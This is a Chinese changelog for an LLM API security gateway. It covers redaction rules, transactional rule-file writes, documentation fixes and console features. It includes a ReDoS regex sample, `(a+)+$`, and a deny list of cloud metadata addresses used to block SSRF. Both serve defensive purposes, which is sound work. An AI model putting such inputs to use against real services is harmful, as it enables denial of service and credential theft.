  - 五个入口签名改为接收 `route: str` 而非布尔：路由→集合的映射只有一份实现，调用方无法把
    映射关系写错。`relaxed_patterns` 在底层两个函数上改为**必填**，遗漏即 `TypeError`，
    不再静默取 relaxed。
  - 删除 `_RESPONSES_RELAXED_REDACTION_ROLES`。
  - 新增 `aegisgate/tests/test_forward_redaction_route_derived.py`（18 条）。

### Changed（行为变更：请求侧脱敏规则集收敛）

- **V2 请求脱敏改为读取 `redaction.relaxed_pii_ids`**，不再使用硬编码的 `V2_RELAXED_PII_IDS`。
  此前编辑该 YAML 键只影响 V1，V2 岿然不动，且配置面上没有任何迹象能让人发现这一点——
  文档"其余路由跑完整规则集"对 V2 也因此长期失真。
  - 实测两侧在 `pii_patterns` 口径上**只差 `COOKIE_SESSION` 一项**：V2 是 V1 的超集。
    另外两项 `AUTH_BEARER` / `FIELD_SECRET` 属 `field_value_patterns` 层，两侧本就无条件运行——
    V2 只是把它们塞进了一个名为"PII id 集"的常量来表达"恒开"。
  - 因此把 `COOKIE_SESSION` 并入共享默认集（12 → 13 项）完成收敛，**V1 与 V2 都不丢覆盖**。
  - **默认行为变化**：V1 的三条对话路由（`/v1/chat/completions`、`/v1/responses`、`/v1/messages`）
    现在也会脱敏 `COOKIE_SESSION`（形如 `sid=…` / `session_id: …` / `set-cookie: …`）。
    这是**增加**脱敏。若你的对话内容里有形似 session id 的字符串且不希望被替换，
    可在 `security_filters.yaml` 的 `relaxed_pii_ids` 中显式列出不含该 id 的集合。
  - V2 的 field 层改为无条件运行（与 V1 管道层一致），不再受 PII 集合增删影响。
  - 新增 `aegisgate/tests/test_relaxed_pii_convergence.py`：钉住"V2 跟随 YAML"、"field 层不被 PII 集
    门控"、"没有一侧丢覆盖"，以及"每个规则派生的 lru_cache 都挂进了热重载失效链"。

### Fixed（文档对齐审计）

- **`AEGIS_CONFIG_DIR` 布局下密钥轮换静默失效**：控制台密钥页用 `Path.cwd()/"config"` 定位密钥文件，
  而 `storage/crypto` 读 `AEGIS_CONFIG_DIR`。两者不一致时，轮换把新 Fernet 密钥写到 `crypto` 从不读的
  位置——界面报轮换成功，旧密钥继续生效。三处解析器（`crypto`、`config/redact_values`、控制台密钥页）
  收敛到 `aegisgate/config/paths.config_dir()`。此前该缺陷只以 `strict=True` 的 xfail 标记存在于
  `test_ui_key_rotate_honours_aegis_config_dir`，标记已移除。默认部署（compose 与裸机在仓库根启动）
  两条路径本就重合，不受影响。
- **Docker 下 `AEGIS_PORT` 不生效**：`Dockerfile` 的 `CMD` 硬编码 `--port 18080`，而 `settings.port`
  只用于渲染客户端 Base URL。按 README_zh §4「改三处」操作会得到一个监听 18080、映射却指向新端口的容器。
  启动命令改读 `${AEGIS_PORT:-18080}`；绑定地址仍固定 `0.0.0.0`（容器的网络边界是端口映射，且
  `AEGIS_HOST` 默认 `127.0.0.1`，跟随它会让一份标准 `.env` 产出不可达的容器）。
- **控制台文档页由黑名单改为白名单**：此前服务根目录下除少数具名排除项外的全部 `*.md`。`.gitignore`
  里的本地报告 `OPTIMIZATION_PLAN.md`、`task_plan.md`、`notes.md`、`FINAL_REPORT.md` 从未在排除列表里，
  开发机上存在这些文件时会被有会话的用户读到。黑名单只能列出已经想到的文件，改为白名单后新增文件默认不服务。

### Added（文档对齐审计）

- **单进程约束的运行时信号**（ROADMAP R4 第 1 层）：新增 `aegisgate/core/process_identity.py`。
  启动日志与 `/health`、`/ready` 都带 `pid` 与 `instance`；检测到 `WEB_CONCURRENCY` /
  `UVICORN_WORKERS` / `GUNICORN_WORKERS` / `GUNICORN_CMD_ARGS` / `--workers N` 大于 1 时打 ERROR，
  并在探针 body 里带 `multiprocess_warning`。**只告警，不阻止启动**——worker 子进程通常看不到父进程
  的启动参数，硬拦会同时制造漏检与误检两种反向故障。
- 三条文档守护测试：规则工作台的组数/条数按 `_PANEL_OWNED_SECTIONS` 扣除后再比对（此前从 YAML 计数，
  测试绿而文案错）；`request_redaction/settings` 的强制 `If-Match` 与文档描述绑定；控制台文档页白名单
  与仓库根对齐。`ROADMAP.md` 纳入链接/锚点检查（但排除在配置项检查外——它需要指名已删除的字段）。

### Changed（文档对齐审计）

- `core/confirmation_flow.py` → `core/block_reasons.py`：yes/no 确认流程移除后，该模块只做
  reason→文案映射，文件名是最后一处误导。
- 请求侧脱敏在文档中由「V1/V2 两桶」改为**六执行面**模型（README、README_zh、WEBUI-QUICKSTART）。
  两桶叙述表达不出两件事：对话路由的**打分**跑全量集而**转发层**跑 relaxed 集；`/v2/` 跑的是另一套
  硬编码 15 项、完全不读 `relaxed_pii_ids`。原文档称「其余路由跑完整规则集」，对 v2 不成立。
- `README_zh.md` 错误响应格式由「两类」更正为三类，补上安全边界拒绝包裹（无 `request_id`）。
- `gw_tokens.json` 在 `README_zh.md` 与 `config/README.md` 中原写「重启后生效」，实际在热重载
  watcher 内，即时生效；`config/README.md` 的表格与文末说明本就是对的，属同文件自相矛盾。
- `README_zh.md §上游接入` 收敛为上游表 + 三场景判断依据，细节下沉到 `UPSTREAM-QUICKSTART.md`
  （ROADMAP 单点待办中记录的重复项）。
- `config/.env.example` 补齐 16 项此前无处可查的配置（含 `AEGIS_HOST`/`AEGIS_PORT`、
  `AEGIS_PENDING_DATA_TTL_SECONDS`、`AEGIS_NONCE_CACHE_BACKEND` 等）。
- `README.md` 架构图的过滤器顺序与 `_build_pipeline()` 对齐（此前与该文件自己的 Security Pipeline
  章节矛盾），并补上运维端点表、`/__gw__/add|remove`、launcher 与改端口章节。
- CHANGELOG 顶部不再声称遵循 Keep a Changelog——本文件目前没有带日期的版本节。

### Added

- **PII 规则的 `enabled` 开始真正生效，并在同一版本提供对应 UI**。此前 `redaction.pii_patterns`
  条目上的 `enabled` 字段没有任何读取者：写了 `enabled: false` 的规则照常编译、照常脱敏。
  现在 V1 管道层、V1 转发层与 V2 三处编译循环统一读同一个谓词
  （`config/security_rules.rule_enabled()`），控制台面板也读它——**面板显示为停用的规则，
  不可能仍在改写流量**。

  谓词是 fail-safe 的：只有显式的布尔 `false` 才停用规则。`enabled: "false"`（字符串）或
  `enabled: 0` 一律按启用处理——对脱敏规则来说，「继续脱敏」是歧义值的安全读法，而控制台只会写真布尔。
  legacy 的字符串形式条目没有这个字段可读，恒编译。

  **升级前请检查配置里是否已存在 `enabled: false`**：这些规则此前一直在运行，本版本起将真正停用。
  上一版本的面板会列出它们并给出「待启用语义」告警。
  **回滚前同样需要确认**：旧版本忽略该字段，会把这些规则重新启用。

- **新增 `PATCH /__ui__/api/request_redaction/settings`**，只接受强类型领域操作，不接受任意 key path：

  - `relaxed.set_mode`（`default` / `all`）、`relaxed.set_membership`、
    `relaxed.materialize_custom`、`relaxed.remove_unresolved`；
  - `values`：`normalize_nfkc`、`strip_invisible_chars`、`request_prefix_max_len`（有界 1–64）。

  该端点**强制携带具体 `If-Match`**，缺失或 `*` 返回 428。既有 `/__ui__/api/rules/{section}` 与
  `/__ui__/api/rules_action_map` 维持「present 则校验」的历史契约不变——改成强制会让所有不发
  `If-Match` 的既有脚本对**任意**规则组的写入直接失败。

- **控制台面板可管理 PII 规则与 relaxed 集**：逐条启用/停用、逐条 relaxed 归属、增删改、
  正则测试（复用规则工作台的正则实验室，含服务端固定对抗样本探针）、以及三个归一化参数。
  两个控件各写一个维度：**停用不会删除 relaxed 归属**，重新启用后的范围没有隐藏状态。

  relaxed 模式之间的转换不对称，因此都要求明确触发：

  - 自定义 → 代码默认：**删除 YAML key**，而不是写入当前默认集合（写入会把它冻结）；
  - 代码默认 → 自定义：以当前默认集合为基线，需要 `confirm_materialize`；
  - 全部 → 自定义：按当前完整 configured ID 集展开，需要 `confirm`，
    确认框列出两处已知的无害不等价（编译失败的条目会被收进来；legacy 字符串 field 条目按
    `FIELD_SECRET_{idx}` 展开，与真正受 relaxed 过滤的 E3/E4 一致）；
  - 任意模式 → 空列表：`confirm_empty` 二次确认并写审计。

  逐条修改采用**增量语义**：未被操作的 field ID 与悬空成员原样保留。新增未知 ID 一律拒绝；
  删除既有悬空 ID 必须走 `remove_unresolved`。存在归一化 ID 冲突时相关写入返回
  `409 id_normalization_conflict`，不替管理员选择保留哪一条。

- **删除 PII 规则会在同一次写入里处理它的 relaxed 归属**，且**没有** `409 rule_referenced`：
  自定义列表模式下一并移除该成员（或按 `confirm_referenced=true` 保留悬空引用）；
  代码默认模式下直接允许删除，响应附「无害悬空引用」提示并写审计——悬空 ID 只会让集合过滤跳过它
  并记录一次告警，为此强制管理员先做一次 relaxed 模式迁移，等于把代码默认集写死进 YAML。

### Changed

- 精确值脱敏从独立的顶层 `<section>` 迁入「请求侧脱敏」面板，改为 `<div id="redact-values">`：
  `#redact-values` 旧书签仍然定位正确，但滚动到该区域时侧栏高亮的是「请求侧脱敏」。
  嵌套 `<section>` 会与包含它的面板争夺 scroll spy（选择器是 `main section[id]`），故用 `div`；
  `.panel` 是类选择器，样式不变。精确值的旧侧栏入口已移除。
- 规则工作台不再列出 `redaction.pii_patterns`——它现在由请求侧脱敏面板端到端管理。
  CRUD 端点保持开放（面板正是通过它们工作），`/__ui__/api/rules` 为该组返回 `hidden: true`。
  这样一条 PII 规则只有一个编辑入口，删除时的 relaxed 后果也总会被展示。
- `enabled` 通过独立的布尔白名单处理，不再经过 `_RULE_EXTRA_STRING_FIELDS`——
  后者会把值 `str()` 成 `"False"`，而非空字符串在 YAML 里是真值。非布尔值返回 400。
- `adapters/v2_proxy/router.py` 的 `_compile_patterns` 由 `pii_patterns`、`field_value_patterns`
  与 `sanitizer.command_patterns` 共用，因此遵守 `enabled` 的行为改为**由调用方显式开启**
  （`honour_enabled=True`），只有两个 redaction 调用点传它。三个 V1 过滤器
  （`filters/sanitizer.py`、`filters/request_sanitizer.py`、`filters/anomaly_detector.py`）
  完全不读该字段，若 V2 单方面遵守，一条 `enabled: false` 的危险命令规则会在 V2 上被关掉、
  在 V1 上继续运行——对一个阻断类检测控件来说是单侧变松。
- `enabled` 只在**确实有编译循环读取它**的规则组上被接受（`redaction.pii_patterns`、
  `redaction.field_value_patterns`），其余规则组返回 400 `field_not_supported`：
  否则写进去的是一个要么毫无效果、要么只在部分执行层生效的字段。
- **PII 规则 ID 采用去空白、大小写不敏感的唯一性校验**（v4 §2.3）。`relaxed_pii_ids` 按归一化后的
  ID 解析，因此同时存在 `EMAIL` 与 `Email` 时它无法判断成员指向哪一条，面板也会因此进入阻断状态。
  此前 CRUD 只做精确字符串比较，等于允许控制台给自己制造这个状态。现在：新增会与既有 ID 归一化比较，
  冲突返回 409 `id_normalization_conflict`；已存在冲突时，针对该 ID 的**修改**被拒绝，
  **删除仍然放行**——删掉其中一条正是唯一的解法。其他规则组的精确匹配契约不变。
- 存在归一化冲突时，`materialize_custom` 与 `remove_unresolved` 一并拒绝：前者会把两种写法
  静默折叠成一个成员。
- 规则更新的审计除字段名外还记录**新值**（正则与 `patterns` 除外）。此前停用一条规则与重新启用它
  留下的审计记录完全相同，看不出发生了什么。relaxed 写入同时记录 `relaxed_members_after` 与
  `relaxed_emptied`。
- 删除一条会让自定义 relaxed 列表清空的规则时，面板会**再问一次**并说明后果，
  而不是替调用方补上 `confirm_empty=true`——服务端为此设的门不能由发起方自己答掉。

### Added

- **控制台新增「请求侧脱敏」面板（只读）**，侧栏位于「安全规则」之前。此前控制台没有任何一处
  说明四个总控各自控制哪一层、一条 PII 规则到底在哪些执行面上生效，也没有说明两类绕过机制的前置条件。
  面板集中回答这些问题，**全部由服务端计算后下发，前端不做任何推导**
  （新端点 `GET /__ui__/api/request_redaction/settings`）：

  - **六个执行面模型**。请求侧脱敏不是「V1 / V2」两桶：E1 V1 管道层·对话路由、E2 V1 管道层·其他路由、
    E3 V1 转发层·对话消息/system/instructions/tools、E4 V1 转发层·multipart 表单字段、
    E5 V1 转发层·通用 `/v1/<subpath>` JSON、E6 V2 请求体。其中 **E1/E3/E4 三个受 `relaxed_pii_ids` 支配**。
    E4 尤其容易被忽略：multipart 路由不在低误报路由白名单里，所以 **E2 用全量集打分，而 E4 用 relaxed 集
    实际改写外发内容**——把一个 ID 移出 relaxed 集，会同时关掉它在上传表单字段上的转发期脱敏。
  - **总控真实作用层**。`enable_redaction` 只控制 V1 管道层，不控制 V1 转发期的 `[REDACTED:ID]`；
    `enable_restoration` 对 `[REDACTED:ID]` 无效；V1 转发期脱敏显示为**强制安全基线，没有关闭开关**。
  - **豁免与绕过按路由分层**。字段级白名单**只保护指定 key/span，不是整请求绕过**；V1 会把 token 注入的 key
    再过一遍 denylist 而 V2 不会，所以面板对每个 key 分别标注「V1 忽略 / V2 生效」；
    上游白名单显示 `allow_public_upstream_whitelist` 与 client_is_internal 两个前置条件的当前值。
  - **覆盖面表**，含此前三处文档都漏掉的一行：**V1 multipart 的文件内容不脱敏、不扫描**，
    字节原样转发，分析文本里只放一个 `[BINARY_CONTENT]` 占位。`/v1/files` 是最容易夹带凭据的通道。
  - **Field 规则只读展示**三层各自的 fallback ID、`field_value_min_len` 下限差异（V1 两层 `max(8,…)`，
    V2 `max(12,…)`）与是否受 relaxed 过滤。本期不提供逐条启停——那会造出「YAML 已停用但 V2 fallback 仍在跑」的假控制。
  - **规则文件路径自检**与影子文件提示（见上一版本的路径统一修复）。
  - 配置里已存在的 `enabled: false` 会显示「待启用语义」告警：当前代码不读取该字段，这些规则仍在运行，
    生效面按「运行中」计算。

  本阶段**保留全部旧入口与旧 CRUD**，规则增删改仍在「安全规则」中进行。

### Changed

- 精确值脱敏面板的「V1/V2 均适用」文案纠正：V1 只对**对话路由的扁平消息文本**生效，
  结构化内容、`instructions`、工具定义、通用 `/v1/<subpath>` JSON 与 multipart 均不生效；
  V2 需 `enable_exact_value_redaction` 与 `v2_enable_request_redaction` 同时开启。替换不可还原。
- 统计卡口径纠正为「管道层去重后的敏感值替换数（含 PII 与 field 规则，统计期内）」：
  该计数**含 field 规则**，且因为相同原文复用同一占位符，它是**唯一敏感值个数**而非命中次数；
  不含 V1 转发层替换、V2 替换与精确值替换（`ExactValueRedactionFilter.report()` 不提供 `replacements`，
  实际贡献恒为 0）。
- `adapters/openai_compat/router.py` 导出公开常量 `WHITELIST_HEADER_DENYLIST`（保留下划线别名），
  `config/security_rules.py` 导出 `DEFAULT_RELAXED_PII_IDS` 与 `configured_redaction_pattern_ids()`，
  供控制台使用，避免反向依赖私有名。
- `core/rules_write.py` 记录最近一次**通过写入后校验**的规则应用，供面板显示「当前运行的是哪一版」；
  重新从磁盘计算一遍集合回答的是另一个问题。
- 面板下发的 `ETag` 改为在构造响应体**之前**读取，并随响应体一并返回（`rules_etag`）。
  原先的顺序会在并发写入时把一个比响应体更新的校验值交给控制台——那正是 `If-Match` 要拦的覆盖；
  改成先读校验值后，并发写入只会让下一次保存变成 409。
- 执行面徽章在被总控关掉时改为置灰加删除线，不再用警告色——那会让一个已关闭的执行面比生效的还醒目。
- Field 层表更正 V2 一列：V2 与 `pii_patterns` 共用同一个编译循环，因此没有 id 的映射条目缺省为
  `rule` 而不是 `field_secret_{idx}`（后者只用于 legacy 字符串条目），并注明 V2 的两条 fallback
  与显式列表**同时**编译，而 V1 只在列表为空时才用 fallback。
- 「查看安全规则原始配置」链接仅在 `field_value_patterns` 确实写在 YAML 里时才渲染：
  规则工作台只列出文件中存在的规则组，否则该链接会落到一个不相干的组上。

### Fixed

- **控制台可能写入运行时从不读取的规则文件（路径解析统一）**。`config/security_rules.py`、
  `core/gateway_ui_routes.py`、`core/hot_reload.py` 三处各自解析 `AEGIS_SECURITY_RULES_PATH`：
  加载器走 `cwd` → 包根 → `AEGIS_BOOTSTRAP_RULES_DIR`，控制台与热重载监听器只试 `cwd`。
  在 `cwd != 应用根目录` 的部署（Docker 镜像、`AEGIS_CONFIG_DIR` 布局）里，控制台会在 `cwd` 下
  凭空建出一份 `security_filters.yaml` 并对它做 ETag、备份与校验，**所有校验都通过、审计记录成功，
  但规则从未生效**。三处现统一调用 `config/security_rules.py` 的 `resolve_rules_file()`。
  **这是本次唯一的对外行为变化**：升级后控制台写入的就是运行时读取的文件；请检查此前是否留下过
  这类「影子文件」（典型位置：启动目录下与 `AEGIS_SECURITY_RULES_PATH` 同名的相对路径）。
- **一条 legacy 字符串形式的 `redaction.field_value_patterns` 会让每个 V2 请求脱敏抛错**。
  `adapters/v2_proxy/router.py` 的 `_compile_patterns` 直接对每一项调用 `item.get("regex")`，
  没有 `isinstance` 判断；而 `lru_cache` 不缓存抛异常的调用，所以 `AttributeError` 会在**每个**
  V2 请求上重新抛出，不是一次性故障。现按 V1 管道层与转发层已有的双分支语义编译
  （V2 侧 id 小写，`field_secret_{idx}`，对齐 `sanitize.py` 的 `FIELD_SECRET_{idx}`）。
- 规则组的最后一条规则被删除后，YAML 里留下的裸 `key:` 会被解析成 `null` 而不是空列表，
  且此后无法再通过控制台加回规则。删除会写出显式的 `key: []`，新增能识别该形态。

### Security

- **规则文件写入改为串行化事务**（`core/rules_write.py`）。此前 `security_filters.yaml` 有三条
  互不加锁的整档 read-modify-write 路径（PII/规则 CRUD、action_map、以及各 section 共用的保存函数），
  `If-Match` 又是在读取「真正被写入的字节」之前校验的。并发写入下的表现不是丢一次编辑，而是
  一份显示「已保存」、实际仍在执行旧策略的安全策略。现在所有写入共用**同一把规则文件级、
  全 section 共享的进程内写锁**，锁内重新读字节、重算 ETag、校验 `If-Match`，然后：
  保留注释地打补丁 → 重新解析并证明本次目标 section 之外的内容逐字节未变 → 在文件外编译
  V1 管道 / V1 转发 / V2 三层的候选正则产物 → 对**新增或修改**的正则跑服务端固定对抗样本探针
  （子进程 + 2s 超时）→ 毫秒级时间戳备份 → 原子替换 → 结构化热重载 → 校验磁盘字节与各层重编译
  产物 → 失败时 **compare-and-restore** 回滚。
- **回滚不再覆盖并发写入者已提交的改动**。无条件恢复旧字节会把另一位管理员刚落盘的规则静默回退；
  现在只有磁盘当前字节仍等于本次写入的字节时才恢复，否则返回 `409 concurrent_write_detected`
  并在响应与审计中标注「未回滚，磁盘已被其他写入者变更」。
- **保存路径不再接受调用方自选的简单样本**。控制台的正则测试器由调用方提供样本，
  用「hello」测 `(a+)+$` 会顺利通过；保存路径改为额外跑一组服务端维护的固定对抗样本，
  超时即拒绝保存，并强制 `MAX_REGEX_LEN` 上限。
- **规则写入全部落审计**：新增/修改/删除、写入失败、回滚结果，以及「检测到并发写入、未回滚」
  这一分支。审计不记录正则命中的敏感原文。
- 规则备份改为毫秒级时间戳并在同毫秒冲突时追加序号（此前连续写入会互相覆盖），
  权限与原文件一致，保留数量有上限，且命名保证不被 `policies_dir.glob("*.yaml")` 当成策略文件。
  `.gitignore` 现覆盖任意目录下的 `*.yaml.bak-*`。
- `_write_rules_text` 不再 `mkdir(parents=True)`：目标目录不存在说明路径解析出了问题，
  应报错而不是造出一棵目录树。
- **写入后的校验现在问了一个答案可能是「否」的问题**。原先的第 12 步把本次写入的字节重新解析、
  与从同一份字节算出的候选产物比较，恒真；真正会出问题的是写完之后某个**缓存**仍在提供旧文档。
  校验改为：从磁盘重新读回字节并重编译，再确认规则加载器提供的 `redaction` 各键与本次写入一致，
  否则判定为失败并回滚（`loader_stale:<key>`）。
- **`reload_security_rules()` 显式失效规则缓存，不再依赖 mtime 判断**。加载器按 `st_mtime_ns`
  缓存，而两次保存可能落在同一个文件系统时间戳刻度内，第二次就会被旧缓存应答、同时控制台报告
  「已生效」。热重载是按名索取的操作，因此先丢缓存再加载
  （新增 `config/security_rules.invalidate_security_rules_cache()`）。
- **写前编译的候选产物现在逐层还原三个层各自的读法**：id 大小写、`field_value_min_len` 下限、
  legacy 字符串条目的位置化 id，以及「V1 只在显式列表为空时才用代码 fallback，而 V2 两者都编译」
  这条关键差异。此前候选把三层当成同一种读法，V2 层因此少了两条恒生效的 fallback。
- **文件里已存在的非映射 `pii_patterns` 条目不再阻断所有写入**。三层运行时本来就跳过这类条目，
  而它没有 id、删不掉，所以为它拒绝一次无关编辑只会让控制台完全无法编辑该文件。
  现在只有**本次写入引入或改动**了这类条目才拒绝（按值比较，在其上方插入规则不算引入）。

### Changed

- **规则编辑器失败时返回错误，不再退回全量 `yaml.dump`**。此前补丁不适用时会 dump 整个文档并
  返回成功，代价是 `security_filters.yaml` 的全部 80 行注释——那些注释就是安全策略的文档。
  现在无法安全打补丁时返回非 2xx 且**不写文件**。为此补齐了两种此前只能靠 dump 兜底的形态：
  与 key 同缩进的 block list（`yaml.dump` 的默认输出），以及键路径的插入/删除。
- `core/rules_editor.py` 新增 `LeafOp` / `apply_leaf_ops` / `render_leaf_ops`：保留注释地插入、
  替换、删除一个键路径。删除是「恢复代码默认值」的实现方式——把当前默认集合写回文件会把它冻结。
  `apply_scalar_update` 被 `render_leaf_ops` 取代（后者还能创建缺失的键）。
- `reload_security_rules()` 返回结构化的分层结果（YAML 加载、OpenAI LRU、V2 LRU、pipeline、
  错误列表、pipeline generation），不再逐层吞掉异常。任一必需层失败都会让本次写入判定为失败并回滚。
- `adapters/v2_proxy/router.py` 导出公开常量 `V2_RELAXED_PII_IDS`（保留 `_V2_RELAXED_PII_IDS`
  别名），供控制台读取，避免反向依赖适配器内部名。

### Documentation

- **文档与代码全面对齐**（本次为文档 + 死配置清理，不改变任何过滤/拦截行为）

  **纠正的事实性错误**

  - `config/README.md` 称 `medium` 档「使用 YAML 声明的 `risk_threshold`」——实际上三档都会缩放。
    `medium` 系数为 `×1.30`，配 `default` 策略（0.85）时 `0.85 × 1.30 = 1.105` 被 clamp 到 **1.0**，
    `low`（×1.60）同样是 1.0，两档在默认策略下完全等价。三处文档补上系数表与实测有效阈值
    （README.md 新增「Security Levels」、README_zh §5.2、config/README.md §配置交互）
  - `config/README.md` 的不可热更新清单写「11 项」且漏了 `allow_public_upstream_whitelist`，
    实际 `_IMMUTABLE_FIELDS` 是 12 项——设了这个公网闸门却不重启会以为已生效
  - README.md 的 PII 特性行与 FAQ 宣称覆盖信用卡/SSN/邮箱/医疗记录，但没写路由限定：
    `/v1/chat/completions`、`/v1/responses`、`/v1/messages` 默认只跑 `relaxed_pii_ids` 凭据子集
    （56 条里的 12 条）。两篇 README 的特性行都补上限定
  - README.md 声称错误响应有 three families 却只给了两个示例；补上第三种（`gateway_auth`
    的无 `request_id` 信封）
  - `OTHER_TERMINAL_CLIENTS_USAGE.md` 的 `invalid_parameters` 排查条目与该文场景无关——
    这个码只由默认关闭的 `/relay/generate` 在缺 `x-upstream-base` 时返回。改为 `token_route_required`
  - README_zh §5.2 只列了 `injection_detector` 的 5 类强制拦截，遗漏 `rag_poison_guard`；并补充说明
    `restoration` / `sanitizer` 的 `block` **只抬分不设 disposition**，语义与前两者不同
  - README_zh 的 `AEGIS_MAX_MESSAGES_COUNT` 未写明只对 `/v1/chat/completions` 生效
  - `config/.env.example` 头部声称「hot-reloadable items are marked」但全文无任何标记；
    「Filter switches (all default to true)」紧接着就是 `AEGIS_ENABLE_SYSTEM_PROMPT_GUARD=false`
  - `README_zh.md` 章节编号从 2.1 直接跳到 2.3（§2.2 从不存在），已顺移并修正交叉引用
  - `CHANGELOG.md` 的历史配置表仍把 `AEGIS_ENABLE_THREAD_OFFLOAD` 写成「保留字段」，
    与本文件「删除无效配置」条目冲突，已加 `[已删除]` 标记

  **补齐的空白**

  - README.md 从未说明 `<YOUR_GATEWAY_KEY>` 从哪来，也没提控制台登录密码就是网关密钥——
    新增「Gateway Key」小节（`cat config/aegis_gateway.key` / `docker compose exec`）
  - README.md 配置表补 20 个只在 README_zh 里有的变量，其中包括 `AEGIS_V2_BLOCK_INTERNAL_TARGETS`
    （v2 SSRF 防护）与 `AEGIS_LOCAL_PORT_ROUTING_HOST`（裸机端口路由必须改成 `127.0.0.1`）
  - **仅支持单进程部署**：统计、限流窗口、内存 nonce 防重放、规则 LRU 缓存、后台 worker 都是
    进程内单例，多进程会静默破裂。此前 9 篇文档没有任何一处写明，README.md 与 README_zh §6 补上
  - `config/README.md` 补上升级时 `init_config.migrate_http_smuggling_regex()` 会定点改写挂载目录里的
    YAML 并留下 `security_filters.yaml.bak-<UTC>`；以及 v2 内置规则表**无条件编译**、
    从控制台删掉那 5 条 `web_http_*` 并不能让 v2 停止命中
  - README.md / README_zh.md 新增文档导航表。此前 `UPSTREAM-QUICKSTART.md` 与 `ROADMAP.md`
    **零入站链接**，英文读者无法发现控制台、上游、终端客户端三篇指南
  - `SKILL.md` 的本地安装漏了 `.[dev]`（照做后 `pytest` 不可用），并补上相关文档链接
  - `ROADMAP.md` 新增 R6（阈值与 `block` 语义一致性，需先决策）、R7（无消费者的配置项），
    以及上游章节重复、CHANGELOG 结构两条待办

### Changed

- **`AEGIS_RISK_SCORE_THRESHOLD` 接上了消费者**：此前 `policy_engine` 的兜底值是硬编码 `0.85`，
  这个被两篇 README、`.env.example` 和控制台配置页共同宣传的「全局风险阈值」没有任何运行时读取者。
  现改为策略 YAML 未声明 `risk_threshold` 时的兜底值。**仓库自带的三个策略都声明了该键，因此默认
  部署的有效阈值不变**；只有自定义的、省略该键的策略 YAML 行为会变（从固定 0.85 变为读该环境变量）
- `aegisgate/core/gateway_ui_routes.py` 的 `_RULE_SECTION_LABELS` 提升为模块级常量，便于测试直接
  比对控制台规则组与 `security_filters.yaml`（纯搬运，无行为变化）

### Removed

- **`AEGIS_TENANT_ID_HEADER`**：租户 id 实际由 `_trusted_scope_id()` 与 `x-aegis-token-hint` 推导，
  该 setting 从来没有读取者，却在控制台配置页可编辑并提示保存成功。配置页可编辑项 100 → 99。
  `Settings` 为 `extra="ignore"`，旧 `.env` 里的残留键不会导致启动失败
- `observability.log_event()` 与 `observability.trace()`：两者都自带
  "Legacy interface preserved for backward compatibility" 注释，但全仓库（含测试）零调用者

### Added

- `test_doc_alignment.py` 新增 5 条守护，把本次人工发现的问题固化进 CI：
  `_IMMUTABLE_FIELDS` 数量与名单必须与 `config/README.md` 一致、控制台分区数与
  `WEBUI-QUICKSTART.md` 一致、规则组/规则条数与 `WEBUI-QUICKSTART.md` 一致、
  **每个 `Settings` 字段都必须有非 UI 非测试的运行时读取者**（`AEGIS_RISK_SCORE_THRESHOLD`
  与 `AEGIS_TENANT_ID_HEADER` 正是这条能自动抓到的）、策略文件缺失时的兜底策略
  `_BUILTIN_DEFAULT_POLICY` 的 `risk_threshold` 必须与 `default.yaml` 一致（`enabled_filters`
  早有守护，这个数是唯一没被钉住的手工副本）；并把 `log_event` / `trace` 加入
  既有的死代码符号守护

### Added

- **控制台首次上手引导**
  - 概览页新增「先把第一个请求跑通」卡片：登录 → 注册上游 Token → 复制 Base URL 三步，每步带完成状态，未完成的那一步直接给出动作按钮
  - 已有 Token 或已配置 `AEGIS_UPSTREAM_BASE_URL` 时自动折叠为「网关已就绪」，折叠状态记在 localStorage
  - 第三步给出可直接复制的 `base_url` 与 `export OPENAI_BASE_URL=...`，这两个值此前只在注册成功的那一次弹窗里出现过

- **Token 列表新增「客户端 Base URL」列**
  - 值由浏览器当前 origin 拼出（与 `gateway_auth._gateway_token_base_url` 同构），带一键复制
  - 此前列表只显示 token 本身，完整的 `/v1/__gw__/t/<token>` 路径在整个控制台里没有任何地方写着，关掉注册弹窗就再也找不回来

- **上游地址连通性测试**：`POST /__ui__/api/tokens/probe`
  - Token 表单里的「测试连通性」按钮。返回 401 / 403 会明确说明「地址通了，只是需要鉴权，属正常」
  - 边界是收紧的：目标先过注册用的同一套校验；云元数据地址（`169.254.169.254`、`metadata.google.internal` 等）直接拒绝；单次请求、不带任何凭据、不跟随重定向、3 秒硬超时；只返回状态码与耗时，**不回传响应体**；复用管理接口限流；每次探测写审计（`ui_upstream_probe`）
  - 私网目标保持允许：本地 Ollama / vLLM / LM Studio 正是这个页面最常配置的上游，`.internal` 后缀规则只适用于转发路径上客户端可控的目标（否则会误伤 Docker 部署文档里的 `host.docker.internal`）

- **配置中心全局搜索**：侧栏「配置」分组顶部新增搜索框，一次过滤全部 8 个分区，无命中的分区连同其导航项一并折叠；快捷键 `/` 聚焦当前可见分区的搜索框

- **配置项「已改」标识与「恢复默认」**：当前值与默认值不同的字段带徽章，旁边给出恢复默认按钮（只回填表单，仍需点保存，不绕过任何服务端校验与范围检查）

### Changed

- **保存配置不再重置整个控制台**
  - `saveSection` 此前在 `renderConfig` 之后又调 `loadBootstrap()`，后者会再拉一次 `/api/config` 并二次渲染，同时重新加载文档目录
  - 结果是保存一个分区会重建全部 8 个面板两次、清空每个面板的搜索框、把「使用说明」强制切回第一篇。现在只刷新概览所需的 bootstrap 字段，并在重建前后保留搜索内容与滚动位置

- **未保存的改动不再静默丢失**：`dirtyFields` 此前是只写的，唯一反馈是一圈蓝边。现在保存按钮显示「（N 项待保存）」，离开页面前有浏览器提示；动作映射同样有待保存计数，切换规则组前会确认

- **文档面板支持表格与链接**：内置 Markdown 渲染器此前既不认表格也不认链接，而 README.md 有 96 行表格、README_zh.md 有 120 行，全部会被拼成一段管道符文本。链接只放行 `http(s)` 与站内 `.md`（相对链接在面板内切换文档），`javascript:` 等一律保留为原文
  - 默认打开的文档由英文 README 改为《Web UI 快速上手》

- **上游地址校验前移**
  - `gateway_keys.upstream_base_error()` 复用转发路径的 `_normalize_upstream_base` 作为唯一真源，注册 / 编辑 Token 时即时拦下缺 scheme、缺主机名、带查询参数或 `#` 片段的地址
  - 此前这些地址能注册成功，直到第一个真实请求才失败，控制台里看不出任何异常
  - 额外拒绝 URL 内嵌的用户名密码（凭据会进日志，应走请求头）——这是收紧，不是放宽
  - 表单侧同步做即时反馈，并对填成 `/chat/completions`、`/messages` 这类具体端点的情况给出提示

